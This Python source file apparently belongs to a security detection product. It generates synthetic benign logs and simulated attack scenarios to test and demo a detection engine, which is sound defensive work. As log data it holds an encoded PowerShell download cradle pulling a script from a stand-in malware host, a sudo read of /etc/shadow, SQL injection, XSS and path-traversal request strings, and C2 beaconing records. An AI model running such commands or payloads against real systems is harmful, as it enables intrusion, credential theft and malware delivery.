"""Realistic benign traffic generator and multi-stage attack scenario simulator."""

from __future__ import annotations

import json
import random
from datetime import UTC, datetime, timedelta
from typing import Any

from vigil.engine import DetectionEngine

SCENARIOS = {
    "ssh_compromise": "SSH Brute Force -> Account Compromise -> Sudo Escalation",
    "web_intrusion": "Web Recon -> SQLi / XSS / Path Traversal Chain",
    "malware_c2": "PowerShell Dropper -> Malware Alert -> C2 Beaconing",
    "port_scan": "Internal/External Zeek Port Scan + CIDR Intel Hit",
    "dns_tunnel": "High-Entropy DNS Tunneling + Wazuh Host Alert",
    "all": "Full Multi-Stage Demo Dataset (All Scenarios + Baseline Noise)",
}


def _fmt_syslog(ts: datetime) -> str:
    return ts.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def _fmt_clf(ts: datetime) -> str:
    return ts.astimezone(UTC).strftime("%d/%b/%Y:%H:%M:%S +0000")


def _benign_lines(ts: datetime, rng: random.Random) -> tuple[str, str]:
    choice = rng.choice(["http", "http", "zeek", "ssh", "endpoint"])
    if choice == "http":
        ip = rng.choice(["10.0.1.14", "10.0.1.22", "10.0.2.8", "172.16.10.12"])
        path = rng.choice(["/", "/api/health", "/dashboard", "/assets/app.js", "/api/v1/projects", "/docs"])
        status = rng.choice([200, 200, 200, 204, 304])
        line = (
            f'{ip} - - [{_fmt_clf(ts)}] "GET {path} HTTP/1.1" {status} '
            f'{rng.randint(220, 4800)} "-" "Mozilla/5.0 (X11; Linux x86_64)"'
        )
        return "access_log", line
    if choice == "zeek":
        src = rng.choice(["10.0.1.14", "10.0.2.8", "172.16.5.20"])
        dst = rng.choice(["10.0.3.5", "172.16.1.10", "192.168.1.50"])
        port = rng.choice([443, 53, 80, 5432])
        line = json.dumps(
            {
                "ts": ts.timestamp(),
                "uid": f"C{rng.randint(100000, 999999)}",
                "id.orig_h": src,
                "id.orig_p": rng.randint(40000, 65000),
                "id.resp_h": dst,
                "id.resp_p": port,
                "proto": "udp" if port == 53 else "tcp",
                "service": "dns" if port == 53 else "ssl",
                "conn_state": "SF",
                "orig_bytes": rng.randint(120, 2400),
                "resp_bytes": rng.randint(200, 9600),
                "sensor": "zeek-sensor-01",
            }
        )
        return "zeek_conn", line
    if choice == "ssh":
        user = rng.choice(["elena", "nikos", "deploy", "sre-bot"])
        ip = rng.choice(["10.0.10.4", "10.0.10.9"])
        host = rng.choice(["app-srv-01", "app-srv-02", "bastion-01"])
        line = (
            f"{_fmt_syslog(ts)} {host} sshd[{rng.randint(1000, 9000)}]: "
            f"Accepted publickey for {user} from {ip} port {rng.randint(42000, 62000)} ssh2"
        )
        return "auth_log", line

    line = json.dumps(
        {
            "timestamp": ts.isoformat(),
            "host": rng.choice(["wkst-dev-04", "wkst-ops-02", "prod-web-01"]),
            "user": rng.choice(["elena", "marios", "SYSTEM"]),
            "action": "process_created",
            "outcome": "info",
            "process": rng.choice(["/usr/bin/python3", "chrome.exe", "code.exe", "/usr/bin/git"]),
            "command_line": rng.choice(["git status", "python3 manage.py check", "chrome.exe --no-first-run"]),
            "message": "Routine endpoint process start",
        }
    )
    return "endpoint_json", line


def _ssh_compromise_events(base_ts: datetime) -> list[tuple[str, str]]:
    attacker = "198.51.100.44"
    host = "bastion-01"
    items: list[tuple[str, str]] = []
    for i in range(6):
        ts = base_ts + timedelta(seconds=i * 8)
        user = "root" if i < 4 else "admin"
        items.append(
            (
                "auth_log",
                f"{_fmt_syslog(ts)} {host} sshd[{4100 + i}]: Failed password for {user} from {attacker} port {51000 + i} ssh2",
            )
        )
    ts_ok = base_ts + timedelta(seconds=55)
    items.append(
        (
            "auth_log",
            f"{_fmt_syslog(ts_ok)} {host} sshd[4110]: Accepted password for admin from {attacker} port 51020 ssh2",
        )
    )
    ts_sudo = base_ts + timedelta(seconds=80)
    items.append(
        (
            "auth_log",
            f"{_fmt_syslog(ts_sudo)} {host} sudo[4122]: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/bash -c 'cat /etc/shadow'",
        )
    )
    return items


def _web_intrusion_events(base_ts: datetime) -> list[tuple[str, str]]:
    attacker = "203.0.113.77"
    paths = [
        ("/admin/login", 404),
        ("/wp-login.php", 404),
        ("/admin/config", 403),
        ("/api/auth/token", 401),
        ("/admin/backup", 404),
        ("/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users", 200),
        ("/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200),
        ("/static/../../etc/passwd", 403),
        ("/.env", 404),
    ]
    events: list[tuple[str, str]] = []
    for idx, (path, status) in enumerate(paths):
        ts = base_ts + timedelta(seconds=idx * 6)
        events.append(
            (
                "access_log",
                f'{attacker} - - [{_fmt_clf(ts)}] "GET {path} HTTP/1.1" {status} 512 "-" "sqlmap/1.8"',
            )
        )
    return events


def _malware_c2_events(base_ts: datetime) -> list[tuple[str, str]]:
    host = "wkst-fin-09"
    items: list[tuple[str, str]] = [
        (
            "endpoint_json",
            json.dumps(
                {
                    "timestamp": base_ts.isoformat(),
                    "host": host,
                    "user": "j.smith",
                    "src_ip": "172.16.5.19",
                    "action": "process_created",
                    "outcome": "alert",
                    "process": "powershell.exe",
                    "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand IEX(New-Object Net.WebClient).DownloadString('http://dropper.malware.test/stage.ps1')",
                    "domain": "dropper.malware.test",
                    "message": "Suspicious encoded PowerShell download cradle launched by winword.exe",
                }
            ),
        ),
        (
            "endpoint_json",
            json.dumps(
                {
                    "timestamp": (base_ts + timedelta(seconds=24)).isoformat(),
                    "host": host,
                    "user": "j.smith",
                    "src_ip": "172.16.5.19",
                    "action": "malware_detected",
                    "outcome": "alert",
                    "process": "updater_tmp.exe",
                    "command_line": "updater_tmp.exe --encrypt",
                    "file_hash": "deadbeef0123456789abcdef0123456789abcdef0123456789abcdefdeadbeef",
                    "message": "EDR flagged unsigned executable matching known ransomware behavior",
                }
            ),
        ),
    ]
    for i in range(4):
        ts = base_ts + timedelta(seconds=45 + i * 25)
        items.append(
            (
                "zeek_conn",
                json.dumps(
                    {
                        "ts": ts.timestamp(),
                        "uid": f"CC2{i}9912",
                        "id.orig_h": "172.16.5.19",
                        "id.orig_p": 49500 + i,
                        "id.resp_h": "192.0.2.99",
                        "id.resp_p": 4444,
                        "proto": "tcp",
                        "service": "-",
                        "conn_state": "SF",
                        "orig_bytes": 1480 + i * 220,
                        "resp_bytes": 640,
                        "domain": "c2-beacon.bad.example",
                        "sensor": "zeek-sensor-01",
                    }
                ),
            )
        )
    return items


def _port_scan_events(base_ts: datetime) -> list[tuple[str, str]]:
    scanner = "198.51.100.202"
    ports = [21, 22, 23, 80, 443, 445, 3306, 3389, 5432, 8080]
    items: list[tuple[str, str]] = []
    for idx, port in enumerate(ports):
        ts = base_ts + timedelta(seconds=idx * 3)
        items.append(
            (
                "zeek_conn",
                json.dumps(
                    {
                        "ts": ts.timestamp(),
                        "uid": f"CSCAN{idx:03d}",
                        "id.orig_h": scanner,
                        "id.orig_p": 55000 + idx,
                        "id.resp_h": "10.0.1.14",
                        "id.resp_p": port,
                        "proto": "tcp",
                        "service": "-",
                        "conn_state": "S0" if idx % 2 == 0 else "REJ",
                        "orig_bytes": 0,
                        "resp_bytes": 0,
                        "sensor": "zeek-sensor-01",
                    }
                ),
            )
        )
    return items


def _dns_tunnel_and_wazuh_events(base_ts: datetime) -> list[tuple[str, str]]:
    return [
        (
            "endpoint_json",
            json.dumps(
                {
                    "timestamp": base_ts.isoformat(),
                    "host": "prod-web-01",
                    "src_ip": "172.16.5.19",
                    "action": "dns_query",
                    "outcome": "info",
                    "domain": "x9f3k8m2q7v4p1z6n5r8w0t3y2b4d7h.c2-beacon.bad.example",
                    "message": "High-entropy encoded DNS TXT query observed from internal host",
                }
            ),
        ),
        (
            "wazuh",
            json.dumps(
                {
                    "timestamp": (base_ts + timedelta(seconds=18)).isoformat(),
                    "rule": {
                        "id": "100304",
                        "level": 11,
                        "description": "Unauthorized SSH authorized_keys modification detected",
                        "groups": ["syscheck", "persistence"],
                        "mitre": {"id": ["T1098.004"], "tactic": ["Persistence"]},
                    },
                    "agent": {"id": "002", "name": "bastion-01", "ip": "10.0.10.2"},
                    "decoder": {"name": "syscheck"},
                    "data": {"srcip": "198.51.100.44", "dstuser": "admin"},
                    "full_log": "File '/home/admin/.ssh/authorized_keys' checksum changed",
                }
            ),
        ),
    ]


def run_scenario(engine: DetectionEngine, scenario: str = "all", *, seed: int | None = None) -> dict[str, Any]:
    """Generate and ingest realistic security events for a named scenario."""
    rng = random.Random(seed if seed is not None else random.randint(1, 10_000_000))
    now = datetime.now(UTC)
    batch: list[tuple[datetime, str, str]] = []

    if scenario == "all":
        # Spread baseline benign events across the past 20 hours for a realistic dashboard curve
        for _ in range(72):
            offset_min = rng.randint(2, 20 * 60)
            ts = now - timedelta(minutes=offset_min)
            src_type, line = _benign_lines(ts, rng)
            batch.append((ts, src_type, line))

        # Place multi-stage incidents across distinct recent buckets so charts show real spikes
        scenario_specs = [
            (now - timedelta(hours=14), _port_scan_events),
            (now - timedelta(hours=11), _dns_tunnel_and_wazuh_events),
            (now - timedelta(hours=9), _web_intrusion_events),
            (now - timedelta(hours=5), _malware_c2_events),
            (now - timedelta(hours=2), _ssh_compromise_events),
            (now - timedelta(minutes=25), _web_intrusion_events),
            (now - timedelta(minutes=12), _dns_tunnel_and_wazuh_events),
            (now - timedelta(minutes=8), _malware_c2_events),
            (now - timedelta(minutes=3), _ssh_compromise_events),
        ]
        for base_ts, fn in scenario_specs:
            for idx, (stype, line) in enumerate(fn(base_ts)):
                batch.append((base_ts + timedelta(seconds=idx), stype, line))
    elif scenario == "ssh_compromise":
        for idx, (stype, line) in enumerate(_ssh_compromise_events(now - timedelta(seconds=90))):
            batch.append((now - timedelta(seconds=90 - idx), stype, line))
    elif scenario == "web_intrusion":
        for idx, (stype, line) in enumerate(_web_intrusion_events(now - timedelta(seconds=60))):
            batch.append((now - timedelta(seconds=60 - idx), stype, line))
    elif scenario == "malware_c2":
        for idx, (stype, line) in enumerate(_malware_c2_events(now - timedelta(seconds=150))):
            batch.append((now - timedelta(seconds=150 - idx), stype, line))
    elif scenario == "port_scan":
        for idx, (stype, line) in enumerate(_port_scan_events(now - timedelta(seconds=40))):
            batch.append((now - timedelta(seconds=40 - idx), stype, line))
    elif scenario == "dns_tunnel":
        for idx, (stype, line) in enumerate(_dns_tunnel_and_wazuh_events(now - timedelta(seconds=30))):
            batch.append((now - timedelta(seconds=30 - idx), stype, line))
    else:
        raise ValueError(f"Unknown scenario '{scenario}'. Valid: {', '.join(SCENARIOS)}")

    batch.sort(key=lambda item: item[0])
    total_ingested = 0
    total_errors = 0
    alert_ids: set[str] = set()

    for _, stype, line in batch:
        result = engine.ingest_raw_lines([line], source_type=stype)
        total_ingested += result["ingested"]
        total_errors += result["parse_errors"]
        alert_ids.update(result["alert_ids"])

    return {
        "scenario": scenario,
        "events_ingested": total_ingested,
        "parse_errors": total_errors,
        "alerts_touched": len(alert_ids),
    }


def generate_single_background_event(engine: DetectionEngine) -> dict[str, Any]:
    """Emit one live benign event (occasionally mixing in a subtle probe) for demo streaming."""
    ts = datetime.now(UTC)
    rng = random.Random()
    stype, line = _benign_lines(ts, rng)
    return engine.ingest_raw_lines([line], source_type=stype)
